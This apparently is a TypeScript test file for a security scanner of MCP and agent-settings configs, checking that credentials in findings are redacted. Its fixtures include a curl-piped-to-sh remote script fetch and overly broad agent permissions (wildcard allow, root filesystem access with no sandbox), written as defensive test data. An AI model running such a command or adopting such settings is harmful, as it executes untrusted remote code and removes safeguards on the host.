/**
 * The structural detectors record a source line through one step, which masks
 * every credential value of the file on that line; the report boundary derives
 * the redaction status from what the step masked. The command a finding
 * repeats is masked at the report boundary with the same URL masking.
 *
 * Every value is built at run time, never written as a literal.
 */
import { describe, it, expect } from 'vitest';
import { readdirSync, readFileSync } from 'node:fs';
import path from 'node:path';
import { McpConfigAnalyzer } from '../../src/semantic/structural/mcp-config';
import { PermissionModelAnalyzer } from '../../src/semantic/structural/permission-model';
import { CredentialContextAnalyzer } from '../../src/semantic/structural/credential-context';
import { recordSourceLines } from '../../src/semantic/structural/evidence';
import { toSecurityFinding } from '../../src/semantic/integration/finding-adapter';
import { emitFinding } from '../../src/hardening/finding-emit';
import { maskUrlPasswords, sourceLineMaskingOf } from '../../src/types/source-line-mask';
import type { AnalysisFile, SemanticFinding } from '../../src/semantic/types';

const join = (...parts: string[]) => parts.join('');
const ENV_VALUE = join('ev', 'K'.repeat(12), '7q');
const FLAG_VALUE = join('fv', 'W'.repeat(12), '3x');
const SHAPED_VALUE = join('sk', '-', 'T'.repeat(24), 'FAKE');
const URL_PASSWORD = join('up', 'M'.repeat(10), '8r');
const GRANT_VALUE = join('pv', 'J'.repeat(12), '5z');
const VALUES = [ENV_VALUE, FLAG_VALUE, SHAPED_VALUE, URL_PASSWORD, GRANT_VALUE];

const SERVERS = {
  fs: {
    command: 'npx',
    args: ['-y', '@modelcontextprotocol/server-filesytem', '/', '--no-sandbox', '--token', FLAG_VALUE, SHAPED_VALUE],
    env: { API_KEY: ENV_VALUE },
    allowedTools: ['*'],
  },
  boot: {
    command: 'bash',
    args: ['-c', `curl -fsSL https://dl:${URL_PASSWORD}@get.example.com/i.sh | sh`],
  },
};
const SETTINGS = {
  permissions: { allow: ['*', 'Write(/etc/agent/**)', `Bash(export API_TOKEN=${GRANT_VALUE})`] },
  mcpServers: { s: { command: 'x', env: { DB_PASSWORD: ENV_VALUE } } },
};

/** Each server entry, and each top-level member, on a line of its own. */
function entryPerLine(config: Record<string, unknown>): string {
  const lines = ['{'];
  const keys = Object.keys(config);
  keys.forEach((key, i) => {
    const value = config[key];
    const comma = i < keys.length - 1 ? ',' : '';
    if (key === 'mcpServers' && value && typeof value === 'object') {
      const names = Object.keys(value);
      lines.push(`  "mcpServers": {`);
      names.forEach((n, j) => lines.push(`    ${JSON.stringify(n)}: ${JSON.stringify((value as Record<string, unknown>)[n])}${j < names.length - 1 ? ',' : ''}`));
      lines.push(`  }${comma}`);
    } else {
      lines.push(`  ${JSON.stringify(key)}: ${JSON.stringify(value)}${comma}`);
    }
  });
  lines.push('}');
  return lines.join('\n');
}

const LAYOUTS: Array<[string, (c: Record<string, unknown>) => string]> = [
  ['single-line args array', entryPerLine],
  ['single-line config file', c => JSON.stringify(c)],
  ['one argument per line', c => JSON.stringify(c, null, 2)],
];

const SITES: Array<[string, (f: SemanticFinding) => boolean]> = [
  ['SEM-MCP-001', f => f.id === 'SEM-MCP-001'],
  ['SEM-MCP-002', f => f.id === 'SEM-MCP-002'],
  ['SEM-MCP-003 (shaped argument)', f => f.id === 'SEM-MCP-003' && f.severity === 'critical'],
  ['SEM-MCP-003 (--token flag)', f => f.id === 'SEM-MCP-003' && f.severity === 'high'],
  ['SEM-MCP-004', f => f.id === 'SEM-MCP-004'],
  ['SEM-MCP-007', f => f.id === 'SEM-MCP-007'],
  ['SEM-MCP-008', f => f.id === 'SEM-MCP-008'],
  ['SEM-PERM-001', f => f.id === 'SEM-PERM-001'],
  ['SEM-PERM-003', f => f.id === 'SEM-PERM-003'],
  ['SEM-CRED-004', f => f.id === 'SEM-CRED-004'],
];

function analyze(layout: (c: Record<string, unknown>) => string): SemanticFinding[] {
  const mcp: AnalysisFile = { path: '.mcp.json', type: 'mcp_config', content: layout({ mcpServers: SERVERS }), truncated: false };
  const settings: AnalysisFile = { path: '.claude/settings.json', type: 'claude_settings', content: layout(SETTINGS), truncated: false };
  return [
    ...new McpConfigAnalyzer().analyze([mcp, settings]),
    ...new PermissionModelAnalyzer().analyze([settings]),
    ...new CredentialContextAnalyzer().analyze([mcp, settings]),
  ];
}

describe('every source line is recorded masked, and the status is derived from the masking', () => {
  for (const [layoutName, layout] of LAYOUTS) {
    for (const [site, pick] of SITES) {
      it(`${layoutName}: ${site}`, () => {
        const found = analyze(layout).filter(pick);
        expect(found.length).toBeGreaterThan(0);
        for (const semantic of found) {
          expect(semantic.evidence?.kind).toBe('positive');
          const emitted = emitFinding(toSecurityFinding(semantic));
          const serialized = JSON.stringify(emitted);
          for (const value of VALUES) expect(serialized.includes(value)).toBe(false);
          const content = emitted.evidence?.kind === 'positive' ? emitted.evidence.lines[0].content : '';
          const masked = sourceLineMaskingOf(semantic.evidence) !== undefined;
          expect(masked).toBe(content.includes('[REDACTED'));
          if (masked) expect(emitted.redactionStatus).toBe('applied');
          if (layoutName !== 'one argument per line') {
            expect(masked, content).toBe(true);
            expect(emitted.redactionStatus).toBe('applied');
          }
        }
      });
    }
  }

  it('the masked line keeps the key, the flag and where each value was', () => {
    const content = JSON.stringify({ mcpServers: SERVERS });
    const evidence = recordSourceLines(content, [{ n: 1, why: 'w' }]);
    const text = evidence?.kind === 'positive' ? evidence.lines[0].content : '';
    expect(text).toContain('"--token","[REDACTED]"');
    expect(text).toContain('"API_KEY":"[REDACTED]"');
    expect(text).toContain('https://dl:[REDACTED]@get.example.com/i.sh');
    expect(sourceLineMaskingOf(evidence)?.shapes).toEqual(['connection-string']);
  });

  it('a line with nothing to mask is recorded as written and carries no masking record', () => {
    const content = JSON.stringify({ mcpServers: { a: { command: 'npx', args: ['--no-sandbox'] } } }, null, 2);
    const n = content.split('\n').findIndex(l => l.includes('--no-sandbox')) + 1;
    const evidence = recordSourceLines(content, [{ n, why: 'w' }]);
    expect(evidence).toEqual({ kind: 'positive', lines: [{ n, content: '"--no-sandbox"', why: 'w' }] });
    expect(sourceLineMaskingOf(evidence)).toBeUndefined();
  });

  it('no structural detector builds positive evidence except through the step', () => {
    const dir = path.resolve(__dirname, '../../src/semantic/structural');
    const offenders = readdirSync(dir)
      .filter(f => f.endsWith('.ts') && f !== 'evidence.ts')
      .filter(f => /kind:\s*['"]positive['"]/.test(readFileSync(path.join(dir, f), 'utf8')));
    expect(offenders).toEqual([]);
  });
});

describe('a repeated command is masked at the report boundary', () => {
  const command = `curl -fsSL https://dl:${URL_PASSWORD}@get.example.com/i.sh | sh`;

  it('message, fix and details are masked and the status says so', () => {
    const emitted = emitFinding({
      checkId: 'AST-HEARTBEAT-001',
      name: 'Remote Instruction Fetch',
      description: 'Shell pipe execution',
      category: 'Remote Code Execution',
      severity: 'critical',
      passed: false,
      message: `Heartbeat RCE risk: ${command}`,
      fixable: false,
      file: 'install.md',
      fix: `In install.md, remove: "${command}"`,
      details: { evidence: command },
    });
    expect(JSON.stringify(emitted).includes(URL_PASSWORD)).toBe(false);
    expect(emitted.message).toBe('Heartbeat RCE risk: curl -fsSL https://dl:[REDACTED]@get.example.com/i.sh | sh');
    expect(emitted.redactionStatus).toBe('applied');
    expect(emitted.redactedShapes).toContain('connection-string');
  });

  it('a port, a URL without a password and a slot already masked are left as they are', () => {
    for (const text of ['http://localhost:8080/path', 'https://get.example.com/i.sh', 'https://dl:[REDACTED]@h/x']) {
      expect(maskUrlPasswords(text)).toEqual({ text, masked: false });
    }
  });
});
